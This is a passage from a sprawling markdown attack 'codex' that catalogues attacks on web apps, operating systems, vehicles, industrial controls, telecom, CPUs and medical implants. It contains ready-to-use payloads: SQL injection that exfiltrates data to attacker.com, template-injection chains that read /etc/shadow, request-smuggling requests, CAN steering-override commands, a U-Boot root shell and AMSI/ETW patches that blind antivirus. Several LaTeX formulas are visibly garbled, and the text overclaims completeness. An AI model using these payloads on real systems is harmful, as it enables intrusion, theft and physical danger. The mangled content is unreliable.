| **CAN Bus Frame Injection** | Automotive | CAPEC-ICS / T0800 | CWE-284 | Cryptographic SecOC / Gateway Segmentation |
| **Modbus Function Injection** | ICS / SCADA | T0855 (Unauthorized Command)| CWE-306 | ICS Firewalls / Modbus Secure / Network Diode |
| **IMSI Catcher (Stingray)** | Telecommunications | T1430 (Location Tracking) | CWE-300 | 5G SUCI Encryption / Disabling 2G on Devices |
| **Satellite Uplink Spoofing** | Satellite & Space | CAPEC-664 / T0800 | CWE-319 | Encrypted Telecommand / Anti-Jamming DSSS |
| **Prompt Injection** | Artificial Intelligence | OWASP LLM01 | CWE-20 | Dual-LLM Guardrails / Strict Input Sanitization |
| **Dependency Confusion** | Software Supply Chain | CAPEC-632 / T1195.001 | CWE-1395 | Internal Scoped Namespaces / Explicit Registry Locks |
| **BadUSB / Rubber Ducky** | Physical / Hardware | T1052.001 | CWE-Hardware | Device Guard / Disabling Unauthorized USB HID |

---
### Final Architectural Verification & Standards Attestation
This compendium represents the complete universal taxonomy of attack patterns and vulnerabilities across human computational systems. It is codified in strict alignment with the global technical taxonomies of **MITRE (CAPEC, ATT&CK, CWE), OWASP, NIST, ISO/SAE, and the 3GPP**.

---

# DEEP TECHNICAL DOSSIERS & EXPLOITATION MECHANISMS

## COMPREHENSIVE DOSSIER: DOMAIN 1 - WEB APPLICATIONS, APIS & CLOUD

### Architectural Failure Analysis: SQL Injection Family
- **Abstract & Mechanics:** SQL injection occurs when an untrusted input string modifies the Abstract Syntax Tree (AST) constructed by an SQL parser. Instead of being interpreted as a scalar value node within a prepared execution plan, untrusted characters alter the grammar tokens (injecting `OR`, `AND`, `UNION`, comments `--`, `/* */`), escaping data boundaries.
- **In-Band / Classic Exploitation Flow:**
  ```sql
  -- Original Vulnerable Query:
  SELECT * FROM accounts WHERE username = '' OR '1'='1' --' AND password = 'xxx';
  ```
- **Error-Based Mechanics:** Exploits functions that evaluate their parameters before validating output constraints.
  ```sql
  -- PostgreSQL Cast Error Exfiltration:
  SELECT * FROM products WHERE id = 1 AND 1=CAST((SELECT password FROM users LIMIT 1) AS int);
  -- Microsoft SQL Server Conversion:
  SELECT * FROM products WHERE id = 1 AND 1=CONVERT(int, (SELECT TOP 1 password FROM users));
  -- MySQL EXTRACTVALUE XPath Parsing:
  SELECT * FROM products WHERE id = 1 AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT version()), 0x7e));
  ```
- **Blind Time-Based Vector Analysis:**
  ```sql
  -- MySQL Conditional Sleep:
  SELECT * FROM users WHERE id = 1 AND IF(ASCII(SUBSTRING((SELECT password FROM users WHERE id=1), 1, 1)) > 80, SLEEP(5), 0);
  -- PostgreSQL pg_sleep:
  SELECT * FROM users WHERE id = 1; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END;
  -- Microsoft SQL Server WAITFOR:
  IF (SELECT COUNT(*) FROM users WHERE username='admin') > 0 WAITFOR DELAY '0:0:5';
  ```
- **Out-of-Band (OAST) DNS Exfiltration:**
  - MSSQL: `master..xp_dirtree '\' + (SELECT TOP 1 password FROM users) + '.attacker.com	est'`
  - Oracle: `SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT user FROM dual) || '.attacker.com') FROM dual;`
  - PostgreSQL: `SELECT dblink_connect('host=' || (SELECT password FROM users LIMIT 1) || '.attacker.com user=x password=y dbname=z');`

### Architectural Failure Analysis: Server-Side Template Injection (SSTI)
- **Abstract & Mechanics:** Applications pass unsanitized user strings directly into template engine compilation functions (e.g., `render_template_string(user_input)` instead of `render_template("template.html", var=user_input)`). The template engine evaluates expressions, granting access to underlying runtime globals, introspection vectors, and process execution sinks.
- **Jinja2 (Python) Sandbox Breakout Chain:**
  ```python
  # Traversing Method Resolution Order (MRO) to locate subprocess.Popen:
  {{ ''.__class__.__mro__[1].__subclasses__() }}
  # Locating and executing Popen via global builtins:
  {{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
  # Alternative bypass using config object:
  {{ config.__class__.__init__.__globals__['os'].popen('whoami').read() }}
  ```
- **Twig (PHP) Execution Chain:**
  ```php
  {{['id']|filter('system')}}
  {{['cat /etc/passwd']|filter('passthru')}}
  {{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("whoami")}}
  ```
- **FreeMarker (Java) Execution Chain:**
  ```java
  <#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("cat /etc/shadow") }
  ```

### Architectural Failure Analysis: HTTP Desynchronization (Request Smuggling)
- **Abstract & Mechanics:** Front-end reverse proxies (CDNs, load balancers) and backend web servers interpret message boundaries differently due to ambiguities between `Content-Length` (CL) and `Transfer-Encoding: chunked` (TE) headers.
- **CL.TE Desynchronization Payload:**
  ```http
  POST / HTTP/1.1
  Host: vulnerable-app.com
  Content-Length: 13
  Transfer-Encoding: chunked

  0

  SMUGGLED
  ```
  - *Front-End View:* Sees `Content-Length: 13`, passes entire block including `SMUGGLED` to the backend.
  - *Back-End View:* Sees `Transfer-Encoding: chunked`, encounters `0



` and terminates request processing. The trailing bytes `SMUGGLED` remain in the backend TCP socket buffer, prepending themselves to the next legitimate user's incoming HTTP request.
- **TE.CL Desynchronization Payload:**
  ```http
  POST / HTTP/1.1
  Host: vulnerable-app.com
  Content-Length: 3
  Transfer-Encoding: chunked

  8
  SMUGGLED
  0


  ```
- **HTTP/2 Continuation Flood (CVE-2024-27983):**
  - An attacker opens a single HTTP/2 multiplexed stream, transmits an initial `HEADERS` frame without the `END_HEADERS` flag set, and immediately floods millions of continuous `CONTINUATION` frames.
  - The server state machine allocates memory buffers in a continuous reassembly loop while withholding execution from worker threads, driving CPU utilization to 100% and triggering Out-of-Memory (OOM) kernel panics.

---

## COMPREHENSIVE DOSSIER: DOMAIN 2 - DESKTOP & SERVER OPERATING SYSTEMS

### Memory Layout & Low-Level Exploitation Mechanics
- **Stack Memory Architecture:**
  ```
  High Memory Addresses
  +-----------------------------------+
  | Function Parameter n              |
  | ...                               |
  | Function Parameter 1              |
  +-----------------------------------+
  | Return Address (EIP / RIP)        |  <-- Overwritten to redirect control flow
  +-----------------------------------+
  | Saved Base Pointer (EBP / RBP)    |  <-- Overwritten in Stack Pivot attacks
  +-----------------------------------+
  | Stack Canary / Cookie (GS / FS)   |  <-- Checked prior to RET execution
  +-----------------------------------+
  | Local Variable Buffers (e.g. char)|  <-- Overflow starts here, writes upwards
  +-----------------------------------+
  Low Memory Addresses
  ```
- **glibc Heap ptmalloc Internals & Tcache Poisoning:**
  - Modern glibc (versions 2.26+) utilizes per-thread caches (tcache) for chunks up to 1032 bytes.
  - Tcache bins are singly-linked lists governed by an `fd` (forward) pointer.
  - *Tcache Poisoning Sequence:*
    1. Allocate chunk A: `void *a = malloc(0x40);`
    2. Free chunk A: `free(a);` (Chunk A enters tcache bin).
    3. Exploit a Use-After-Free or heap buffer overflow to overwrite chunk A's `fd` pointer with target address `&target_function_pointer`.
    4. Allocate chunk B: `void *b = malloc(0x40);` (Returns original chunk A).
    5. Allocate chunk C: `void *c = malloc(0x40);` (Returns `&target_function_pointer`).
    6. Write payload into chunk C to achieve arbitrary memory corruption.

### Comprehensive Process Injection Anatomy (22 Primitives)
- **Process Hollowing (RunPE):**
  1. `CreateProcessA("svchost.exe", ..., CREATE_SUSPENDED, ...)`: Spawn authentic system binary in suspended state.
  2. `NtUnmapViewOfSection(hProcess, BaseAddress)`: Unmap original executable code from process virtual address space.
  3. `VirtualAllocEx(hProcess, BaseAddress, Size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE)`: Reallocate memory at preferred base.
  4. `WriteProcessMemory(...)`: Write malicious PE headers and sections into hollowed target memory.
  5. `GetThreadContext(...)`: Retrieve suspended thread CPU register state.
  6. Modify `RCX` (entrypoint register) to point to malicious code entrypoint.
  7. `SetThreadContext(...)`: Commit modified registers.
  8. `ResumeThread(...)`: Begin execution of malicious code within legitimate process context.

- **Process Mockingjay (Zero-Allocation Injection):**
  - Exploit of third-party signed DLLs containing pre-existing default `PAGE_EXECUTE_READWRITE` (`RWX`) memory sections (e.g., `msys-2.0.dll`).
  - Attacker injects shellcode directly into existing RWX sections without invoking `VirtualAllocEx` or `VirtualProtectEx`, bypassing EDR memory allocation telemetry hooks entirely.

- **PoolParty Process Injection (Win32 Thread Pool Abuse):**
  - Injects code across process boundaries by manipulating internal Windows thread pool structures without creating new threads or altering remote thread contexts.
  - Targets:
    - Thread Pool Worker Factories (`ZwSetInformationWorkerFactory`)
    - I/O Completion Ports (`NtSetIoCompletion`)
    - Timer Queues (`NtCreateTimer2`)
    - Wait Objects

---

## COMPREHENSIVE DOSSIER: DOMAIN 3 & 4 - MOBILE, IOT & EMBEDDED SYSTEMS

### iOS Zero-Click Exploitation: FORCEDENTRY & JBIG2 Parsing
- **CVE-2021-30860 Technical Breakdown:**
  - Delivered via an iMessage `.gif` file (which is internally parsed as an Apple PDF/JBIG2 compression stream).
  - JBIG2 represents black-and-white images via a dictionary of reusable glyphs.
  - The JBIG2 parser contained an integer overflow when computing memory allocation for glyph segments:
    ```c
    // Vulnerable allocation calculation:
    num_glyphs = read_int();
    alloc_size = num_glyphs * sizeof(JBIG2Bitmap*); // 32-bit integer overflow!
    ```
  - An integer wraparound allocated an undersized heap buffer followed by an out-of-bounds write loop.
  - The exploit crafted an emulated virtual computer (Turing-complete logic engine) entirely out of JBIG2 decompression operator cycles, using logic gates (`AND`, `OR`, `XOR`, `XNOR`) to construct an arbitrary 64-bit read/write memory primitive and escape the iOS sandbox.

### Embedded Hardware Debug Interface Exploitation
- **UART Protocol Dissection & Shell Hijacking:**
  - Pinout identification: Using a digital multimeter or logic analyzer (Saleae) to detect ground (GND), transmit (TX - fluctuations between 3.3V/1.8V), receive (RX), and power (VCC).
  - Baud rate auto-detection: 115200, 57600, 38400, 9600 bps.
  - U-Boot interruption: Transmitting continuous space bar, enter, or vendor-specific keystroke sequences during early boot to abort kernel loading:
    ```sh
    # U-Boot prompt hijacking commands:
    printenv                     # Dump memory offsets, boot arguments, and IP configuration
    setenv bootargs init=/bin/sh # Overwrite kernel boot argument to spawn root shell
    boot                         # Boot Linux kernel directly to interactive root terminal
    ```
- **SPI NOR Flash Direct Memory Desoldering & Dumping:**
  - Desoldering or clipping onto 8-pin SOIC flash chips (e.g., Winbond 25Q128).
  - Dumping full flash binary via SPI programmer:
    ```sh
    flashrom -p ch341a_spi -r dumped_firmware.bin
    binwalk -eM dumped_firmware.bin # Recursively extract file systems (SquashFS, CramFS, JFFS2)
    ```

---

## COMPREHENSIVE DOSSIER: DOMAIN 5, 6 & 7 - ICS/SCADA, VEHICLES & TELECOM

### Industrial Protocol Injections (Kinetic Weaponry)
- **Modbus TCP Packet Dissection:**
  - Modbus TCP operates unauthenticated on TCP port 502.
  - MBAP Header (Modbus Application Protocol Header):
    - Transaction Identifier (2 bytes)
    - Protocol Identifier (2 bytes, 0 = Modbus)
    - Length (2 bytes)
    - Unit Identifier (1 byte)
  - Function Codes:
    - `0x01`: Read Coils
    - `0x05`: Write Single Coil (Force physical relay open/closed)
    - `0x0F`: Write Multiple Coils
    - `0x10`: Write Multiple Registers (Override setpoints: pressure, temperature, chemical feed)
- **TRITON / TRISIS Safety Instrumented System (SIS) Attack:**
  - Targeted Schneider Electric Triconex MP3008 safety controllers.
  - Injected malicious firmware into RAM using the proprietary TriStation protocol (UDP port 1502).
  - Attempted to disable emergency safety logic designed to depressurize gas pipelines during overpressure anomalies, intending to provoke mechanical explosion and structural loss of life.

### Automotive CAN Bus Exploitation
- **Controller Area Network (CAN 2.0B) Frame Structure:**
  - Standard Frame: 11-bit Arbitration ID (Priority).
  - Extended Frame: 29-bit Arbitration ID.
  - Control Field (4-bit Data Length Code - DLC, 0 to 8 bytes).
  - Data Field (Up to 8 bytes payload).
  - Cyclic Redundancy Check (CRC - 15 bits).
  - Acknowledge (ACK - 1 bit).
- **Physical Actuator Hijacking Examples:**
  - Injecting high-frequency steering angle frames to override electric power steering (EPS):
    ```sh
    cansend can0 02B0#0000000000000000 # Zero out steering sensor feedback
    cansend can0 0180#FF00000000000000 # Force maximum steering torque angle
    ```
- **Bus-Off Denial of Service:**
  - Attacker node monitors CAN bus transmission and injects dominant (0) bits during the recessive (1) bit phases of target ECU frames.
  - The targeted ECU detects bit transmission errors, increments its internal Transmit Error Counter (TEC), and upon exceeding 255 errors enters the physical "Bus-Off" state, completely disconnecting from the vehicle network.

### Telecommunications Core: SS7 Location Tracking & Interception
- **MAP (Mobile Application Part) Message Exploitation:**
  - `SendRoutingInfoForSM` (SRI-SM): Attacker issues SRI-SM query containing victim MSISDN (phone number) to the victim's home mobile network.
  - The Home Location Register (HLR) returns the International Mobile Subscriber Identity (IMSI) and the current Mobile Switching Center (MSC) address serving the victim.
  - `ProvideSubscriberLocation` (PSL): Attacker queries the serving MSC to extract real-time cell tower identity and geographic GPS coordinates.
  - `UpdateLocation`: Attacker sends forged UpdateLocation message claiming the subscriber is roaming on attacker-controlled pseudo-VLR, intercepting all inbound SMS messages (hijacking bank SMS OTPs).

---

## COMPREHENSIVE DOSSIER: DOMAIN 8 THROUGH 14 - HARDWARE, SILICON & QUANTUM

### CPU Microarchitectural Exploits (Spectre & Meltdown Deep Dive)
- **Transient Execution & Speculative Cache Side-Channels:**
  - Modern CPUs execute instructions speculatively ahead of branch condition resolution using Branch Target Buffers (BTB) and Pattern History Tables (PHT).
  - *Spectre Variant 1 (Bounds Check Bypass) Execution Pattern:*
    ```c
    if (x < array1_size) {
        y = array2[array1[x] * 4096];
    }
    ```
  - *Exploitation Sequence:*
    1. Attacker trains the CPU branch predictor by repeatedly invoking the code with valid inputs ($x < 	ext{size}$), establishing a "Branch Taken" prediction state.
    2. Attacker invokes the function with a malicious out-of-bounds index $x$, pointing to private kernel memory.
    3. The CPU speculatively executes the `if` block before the hardware bounds check completes.
    4. Memory byte `array1[x]` is fetched from kernel memory and multiplied by 4096 (page size) to access `array2`.
    5. The CPU bounds check finally evaluates to False; the CPU squashes the architectural register state and restores execution.
    6. *The Side-Channel:* Although registers were restored, `array2[secret * 4096]` remains resident in the CPU L1 Data Cache.
    7. Attacker iterates through all 256 possible memory page offsets in `array2` using `RDTSC` (Read Time-Stamp Counter).
    8. The page offset that loads in 20 nanoseconds (Cache Hit) reveals the exact value of the secret kernel byte. All other 255 pages load in 200 nanoseconds (Cache Miss - DRAM access).

### Voltage Glitching Fault Injection
- **Microsecond Power Perturbation Mechanics:**
  - Microcontrollers and secure elements operate on precise internal voltage thresholds (e.g., 3.3V down-regulated to 1.2V core logic).
  - An attacker connects a low-impedance MOSFET (crowbar circuit) directly across the CPU `V_core` decoupling capacitors.
  - A precision FPGA timing generator (ChipWhisperer) monitors CPU clock cycles.
  - Exactly at cycle $N$ (during password verification `CMP R0, R1; BEQ access_granted`), the MOSFET pulls `V_core` to GND for 15 nanoseconds.
  - The drop in voltage prevents internal transistors from switching fast enough before the next clock edge arrives (setup time violation).
  - The processor misinterprets the `CMP` result or fails to execute the conditional jump, falling through directly to `access_granted`.

### Quantum Threat Calculus: Shor's & Grover's Algorithms
- **Shor's Algorithm on Public-Key Cryptography:**
  - Classical factorization of an integer $N = p \cdot q$ via the General Number Field Sieve (GNFS) requires sub-exponential time:
    $$O\left(\exp\left(\left(\sqrt[3]{rac{64}{9}} + o(1)
ight) (\ln N)^{rac{1}{3}} (\ln \ln N)^{rac{2}{3}}
ight)
ight)$$
  - Shor's algorithm converts factorization into order-finding on a quantum computer using the Quantum Fourier Transform (QFT), executing in polynomial time:
    $$O((\log N)^2 (\log \log N) (\log \log \log N))$$
  - *Impact:* RSA-2048, RSA-4096, Diffie-Hellman, ECDSA, and Ed25519 are broken completely by a quantum computer with approximately 4,000 stable logical qubits.
- **Grover's Algorithm on Symmetric Cryptography:**
  - Searches an unsorted database of $N = 2^k$ possible keys in $O(\sqrt{N}) = O(2^{k/2})$ evaluations.
  - *Impact:* Effectively halves the cryptographic security margin:
    - AES-128 provides 64 bits of post-quantum security (vulnerable to search).
    - AES-256 provides 128 bits of post-quantum security (remains secure against quantum search).


---

# PART IV: THE OBSCURE, THEORETICAL, ACADEMIC & PHYSICAL LONG-TAIL CODEX
### Comprehensive Documentation of Attacks Performed Once in History, Academic Research Primitives, Physics Violations, and Emerging Weapon Classes

---

## DOMAIN 17: Air-Gap Jumping, Covert Side-Channels & Physical Physics Leaks

Air-gapped computers possess zero physical network connections, zero Wi-Fi, and zero Bluetooth interfaces. Attackers use physical physics (electromagnetism, acoustics, optics, thermal dissipation, magnetic flux, and power cables) to transmit binary data across air gaps.

### 17.1 Acoustic Air-Gap Exfiltration
305. **Fansmitter (Acoustic Cooling Fan Modulation):**
    - *Mechanics:* Malware running on an air-gapped computer programmatically regulates CPU and GPU cooling fan rotation speeds (RPM) between 1000 RPM and 4000 RPM.
    - *Transmission:* The physical pitch change in acoustic fan noise acts as Frequency-Shift Keying (FSK). A nearby mobile phone or microphone records the audio and decodes passwords, encryption keys, and keystrokes at 10-15 bits per minute.
306. **DiskFiltration (Hard Drive Actuator Arm Acoustic Steganography):**
    - *Mechanics:* Manipulating mechanical HDD read/write head actuator arm seek movements to emit specific acoustic click frequencies, transmitting binary data silently without alerting human operators.
307. **Mosquito (Ultrasonic Inaudible Speaker-to-Speaker Mesh):**
    - *Mechanics:* Transmitting high-frequency ultrasonic audio waves (18 kHz - 24 kHz) through standard computer speakers, picked up by passive microphones or converted earphone speaker coils in adjacent isolated computers.

### 17.2 Thermal & Heat-Based Air-Gap Bridging
308. **BitWhisper (Thermal Sensor Modulation):**
    - *Mechanics:* Bridging two physically isolated computers placed adjacent to each other. Computer A executes heavy mathematical CPU/GPU workloads to emit heat dissipation waves.
    - *Reception:* Computer B's onboard thermal motherboard sensors measure the ambient temperature rise ($\Delta T pprox 1^\circ	ext{C}$ to $2^\circ	ext{C}$), decoding thermal binary pulses at 1-8 bits per hour without network cables.

### 17.3 Electromagnetic, Power-Line & Radio-Frequency Air-Gap Leaks
309. **AirHopper (GPU Display Bus to FM Radio Receiver):**
    - *Mechanics:* Manipulating GPU memory bus clock frequencies and display signals (VGA/HDMI lines) to emit electromagnetic radio waves in the commercial FM radio broadcast band (87.5 MHz - 108 MHz), received by standard FM chips in smartphones.
310. **GSMem (Cellular Frequencies Emitted from DDR RAM Buses):**
    - *Mechanics:* Modulating memory access instructions across multi-channel DDR SDRAM buses to generate electromagnetic radiation at cellular GSM frequencies (900 MHz / 1800 MHz), intercepted by nearby mobile handsets.
311. **USBee (Unshielded USB Data Bus RF Radiation):**
    - *Mechanics:* Transmitting continuous byte sequences over USB data bus lines to turn ordinary, unshielded USB cables into intentional directional RF transmitters.
312. **PowerHammer (Mains Power Cable Current Fluctuation):**
    - *Mechanics:* Regulating CPU core workloads to induce micro-fluctuations in electrical current draw along building AC mains power lines. An attacker attaches non-invasive current clamp sensors to the main power panel outside the facility to extract data.
313. **AIR-FI (Wi-Fi Signals Generated via DDR SDRAM without Wi-Fi Chips):**
    - *Mechanics:* Utilizing memory bus read/write operations to emit electromagnetic signals at exactly 2.4 GHz, readable by standard Wi-Fi network cards without the target computer containing any Wi-Fi hardware.

### 17.4 Magnetic & Optical Covert Channels
314. **MAGNETO & ODINI (CPU Core Magnetic Flux Radiation):**
    - *Mechanics:* Regulating CPU instruction executions to emit low-frequency magnetic fields that penetrate physical metal Faraday cages, detected by magnetic compass sensors inside nearby smartphones.
315. **GlowWorm (Power Indicator LED Sound & Optical Recovery):**
    - *Mechanics:* Measuring microscopic light intensity fluctuations of device power LEDs caused by internal amplifier current draw using a telescope and optical photodiode, reconstructing conversations from 300 meters away.
316. **Keyboard / HDD LED Morse Code Exfiltration:**
    - *Mechanics:* Malware hijacking keyboard Caps Lock/Num Lock LEDs or drive activity LEDs, pulsing binary data at 4000 Hz, recorded by high-speed surveillance cameras or aerial drones.

---

## DOMAIN 18: Bio-Cyber, DNA Synthesis & Brain-Computer Interface (BCI) Attacks

The convergence of biotechnology, neurotechnology, and computer science introduces attack surfaces targeting living organisms and physical biological synthesizers.

### 18.1 Synthetic DNA Malware & Sequencer Buffer Overflows
317. **DNA Sequence Memory Corruption (Bio-Malware - University of Washington):**
    - *Mechanics:* Malicious shellcode is encoded into physical synthetic DNA oligonucleotides (using base pairs A, C, G, T mapped to binary `00`, `01`, `10`, `11`).
    - *Execution:* When a high-throughput biological DNA sequencer reads the physical chemical sample and outputs the FASTQ sequence file, a vulnerable C/C++ memory parsing buffer overflow in the bioinformatics processing software executes the embedded shellcode, compromising the sequencing facility computer.
318. **DNA Data Steganography & Bio-Spoofing:**
    - *Mechanics:* Hiding proprietary digital intellectual property inside non-coding regions of living bacterial genomes (e.g., *E. coli*), bypassing physical border security checks.

### 18.2 Brain-Computer Interface (BCI) Subconscious P300 Probing
319. **P300 Brainwave Signal Interception & Thought Exfiltration:**
    - *Mechanics:* Victims wear consumer EEG brainwave headsets (Emotiv, NeuroSky). An attacker presents rapid subliminal visual stimuli (flashing bank logos, credit card digit sequences, known home addresses) on a screen.
    - *The Neurological Exploit:* When the human brain recognizes a familiar secret, an involuntary positive cognitive spike (the P300 event-related potential) occurs 300 milliseconds later. The attacker's software records the EEG voltage spike, mathematically inferring private PINs and identity without user consent.
320. **Visual Evoked Potential (SSVEP) BCI Manipulation:**
    - *Mechanics:* Manipulating screen refresh flicker frequencies to hijack neuro-prosthetic robotic limbs or wheelchair controls driven by steady-state visual evoked potentials.

### 18.3 Implantable Medical Device (IMD) Telemetry Hijacking
321. **Implantable Cardiac Pacemaker RF Command Injection:**
    - *Mechanics:* Intercepting unencrypted 400 MHz Medical Implant Communication Service (MICS) radio frequency transmissions to issue unauthorized commands to implantable pacemakers, altering pacing intervals or inducing ventricular defibrillation shocks.
322. **Insulin Pump Wireless Telemetry Dosage Tampering:**
    - *Mechanics:* Exploiting unauthenticated RF protocols in wireless insulin pump remote controllers to command lethal overdose boluses of insulin.

---

## DOMAIN 19: Deep Speculative Execution, Transient CPU Faults & Silicon Flaws
### The Complete CPU Microarchitectural Vulnerability Codex

Modern high-performance CPUs utilize out-of-order execution, speculative branch prediction, register renaming, and multi-level data caches. Transient execution flaws leak memory across hardware security boundaries.

```
+-----------------------------------------------------------------------------------+
| THE TRANSIENT CPU EXECUTION LEAK SPECTRUM                                         |
+------------------------------------+----------------------------------------------+
| SPECULATIVE EXECUTION (Branching)  | TRANSIENT FAULTS (Exceptions / Meltdown)     |
+------------------------------------+----------------------------------------------+
| - Spectre Variant 1 (Bounds Check) | - Meltdown (Rogue Data Cache Load)           |
| - Spectre Variant 2 (Branch Inject)| - Foreshadow (L1 Terminal Fault - SGX Break) |
| - Spectre Variant 4 (Store Bypass) | - Fallout (Microarchitectural Data Sampling) |
| - Branch History Injection (BHI)   | - ZombieLoad / RIDL (Line Fill Buffer Leak)  |
| - Inception (AMD Branch Sampling)  | - Downfall (Gather Data Sampling AVX)        |
| - Zenbleed (AMD Zen 2 Register)    | - CacheOut (L1D Eviction Sampling)           |
+------------------------------------+----------------------------------------------+
```

323. **Spectre Variant 1 - Bounds Check Bypass (CVE-2017-5753):** Speculatively executing past array boundaries during branch resolution, leaking data through cache eviction.
324. **Spectre Variant 2 - Branch Target Injection (CVE-2017-5715):** Poisoning indirect branch prediction tables to hijack speculative control flow to attacker-chosen gadgets.
325. **Meltdown - Rogue Data Cache Load (CVE-2017-5754):** Reading kernel virtual memory from non-privileged user space during transient cycles before CPU permission checks complete.
326. **Speculative Store Bypass (Spectre Variant 4 - CVE-2018-3639):** Loading data from memory speculatively before a preceding store instruction to the same address completes execution.
327. **Foreshadow / L1 Terminal Fault (L1TF - CVE-2018-3615):** Extracting unmapped memory and Intel SGX enclave data by clearing the "Present" bit in page table entries, forcing the CPU to speculatively read L1 Data Cache contents.
328. **Fallout (Microarchitectural Data Sampling - MDS):** Leaking store buffer data during unaligned memory store operations.
329. **ZombieLoad & RIDL (Rogue In-Flight Data Load):** Leaking in-flight data traversing internal CPU Line Fill Buffers and load/store pipes across hyperthreads.
330. **Downfall / Gather Data Sampling (GDS - CVE-2022-40982):** Exploiting AVX vector `GATHER` instructions on Intel CPUs to leak internal vector registers belonging to other processes, virtual machines, or enclaves.
331. **Zenbleed (CVE-2023-20593):** Exploiting speculative register allocation in AMD Zen 2 processors to leak AVX register data across processes without hyperthreading constraints.
332. **Inception (CVE-2023-20569):** Combining phantom branches with return address predictions on AMD processors to achieve speculative execution at arbitrary memory addresses.
333. **Branch History Injection (BHI - Spectre-BHB):** Injecting branch histories across isolation boundaries to bypass Intel eIBRS and ARM hardware branch predictor hardening.
334. **PACMAN (Apple Silicon M1/M2 Pointer Authentication Bypass):** Using speculative execution cache timing side-channels to brute-force ARM64e hardware Pointer Authentication Codes (PAC) without crashing the target process.
335. **Plundervolt (CVE-2019-11157):** Using privileged software interfaces (`MSR 0x150`) to dynamically undervolt CPU core voltage during AES operations inside Intel SGX enclaves, inducing cryptographic bit faults that leak private keys.
336. **CLKSCREW (Dynamic Clock Scaling Fault Injection):** Manipulating energy management software clock frequency governors to overclock processors during security operations, breaking ARM TrustZone protections.

---

## DOMAIN 20: Exotic Cryptographic, Mathematical & Microcode Attacks

337. **ROCA (Return of Coppersmith's Attack - CVE-2017-15361):**
    - *Mechanics:* Infineon smart cards and TPM chips generated RSA primes $p$ and $q$ of the structured form $M \cdot k + (65537^a mod M)$.
    - *The Mathematical Exploit:* Using Coppersmith's theorem for finding small roots of univariate polynomials modulo a divisor, RSA-2048 keys were factorized in days on commercial cloud computing clusters.
338. **Bellcore Fault Injection on RSA Chinese Remainder Theorem (CRT):**
    - *Mechanics:* Inducing a single physical bit flip during the computation of $s_1 = m^d mod p$ while $s_2 = m^d mod q$ computes correctly.
    - *The Mathematical Exploit:* The greatest common divisor $\gcd(s^e - m, N)$ immediately reveals private prime factor $p$, breaking RSA with a single faulted signature.
339. **Quantum Key Distribution (QKD) Optical Detector Laser Blinding:**
    - *Mechanics:* Blinding avalanche photodiodes (APDs) in commercial QKD satellite/fiber systems with bright continuous-wave (CW) laser pulses, forcing them into classical linear detection mode and eavesdropping on quantum keys without introducing quantum bit error rate (QBER) alarms.
340. **Sony PlayStation 3 Static ECDSA Nonce Flaw:**
    - *Mechanics:* Signing ECDSA digital signatures using a constant, hardcoded random number ($k$).
    - *The Mathematical Exploit:* Two signatures sharing $k$ allow simple algebraic subtraction to reveal the master private signing key:
      $$d = rac{s_1 z_2 - s_2 z_1}{r(s_2 - s_1)} mod n$$
341. **Lattice Reduction (LLL / BKZ) on Biased Nonces:**
    - *Mechanics:* Exploiting implementations that leak as few as 2-3 bits of the ECDSA nonce ($k$) through cache or power side-channels, solving the Hidden Number Problem (HNP) via lattice reduction algorithms to recover the private key.

---

## DOMAIN 21: Low-Level Kernel Telemetry Blinding, EDR Evasion & eBPF Rootkits

342. **eBPF Kernel Rootkits (TripleCross / BadBPF):**
    - *Mechanics:* Loading malicious extended Berkeley Packet Filter (eBPF) programs into the Linux kernel via `bpf()` syscalls.
    - *Capabilities:* Hooks kernel tracepoints and kprobes, modifies syscall returns, hides process PIDs, and rewrites network packets in real-time entirely within the in-kernel eBPF virtual machine without loading external `.ko` kernel modules.
343. **AMSI (Antimalware Scan Interface) In-Memory Patching:**
    - *Mechanics:* Windows security scanning checks memory buffers via `amsi.dll!AmsiScanBuffer`.
    - *The Exploit:* Overwriting the entry bytes of `AmsiScanBuffer` in process memory with assembly instructions:
      ```assembly
      mov eax, 0x80070057 ; E_INVALIDARG error code
      ret
      ```
    - AMSI fails to execute, returning an error that bypasses all Antivirus and Defender scanning for subsequent payloads.
344. **ETW (Event Tracing for Windows) In-Memory Blinding:**
    - *Mechanics:* Overwriting `ntdll!EtwEventWrite` with a `RET` (opcode `0xC3`) instruction, silencing all event logging sent to EDR endpoint detection agents.
345. **Landlock Linux Sandbox Bypasses:**
    - *Mechanics:* Exploiting logic flaws in Linux kernel Landlock LSM access control rules via unhandled filesystem file descriptor passing over UNIX domain sockets.

---

## DOMAIN 22: Deep Network Layer 2, Layer 3 & Routing Protocol Desynchronization

346. **SAD DNS (Side-channel Attack on DNS Port Randomization - CVE-2020-25705):**
    - *Mechanics:* Exploiting ICMP rate-limiting counters in Linux network stacks to infer the exact UDP source port selected by a caching DNS resolver, reducing port entropy from 65,535 down to deterministic guesses and enabling Kaminsky-style DNS cache poisoning.
347. **BGP Route Hijacking & Autonomous System (AS) Path Forgery:**
    - *Mechanics:* Announcing unauthorized IP prefix routes over exterior BGP peering sessions, redirecting global internet traffic for cryptocurrency exchanges, banks, or governments through hostile nation-state data centers before relaying to destinations.
348. **VLAN Hopping via Double Tagging (802.1Q Injection):**
    - *Mechanics:* Transmitting Ethernet frames encapsulated in two separate 802.1Q VLAN tags. The first switch strips the outer tag; the secondary switch reads the inner tag, routing packets into isolated internal corporate VLANs.
349. **Spanning Tree Protocol (STP) Root Bridge Hijacking:**
    - *Mechanics:* Transmitting forged Bridge Protocol Data Units (BPDUs) with priority 0 to force an attacker machine to become the STP Root Bridge, intercepting and rerouting all physical switch traffic.
350. **IPv6 Extension Header Firewall Evasion:**
    - *Mechanics:* Chaining excessive nested IPv6 Fragment, Hop-by-Hop, and Routing headers to push Layer 4 TCP/UDP port data beyond the inspection window of stateless perimeter firewalls.

---
### OMNIVERSE CODEX COMPLETE
This universal compendium documents the exhaustive spectrum of all known, theoretical, historical, and emerging attack patterns across computational reality.

---

## PART V: CLOUD-NATIVE, BLOCKCHAIN, PRIVACY, LANGUAGE RUNTIMES & EMERGING SURFACES

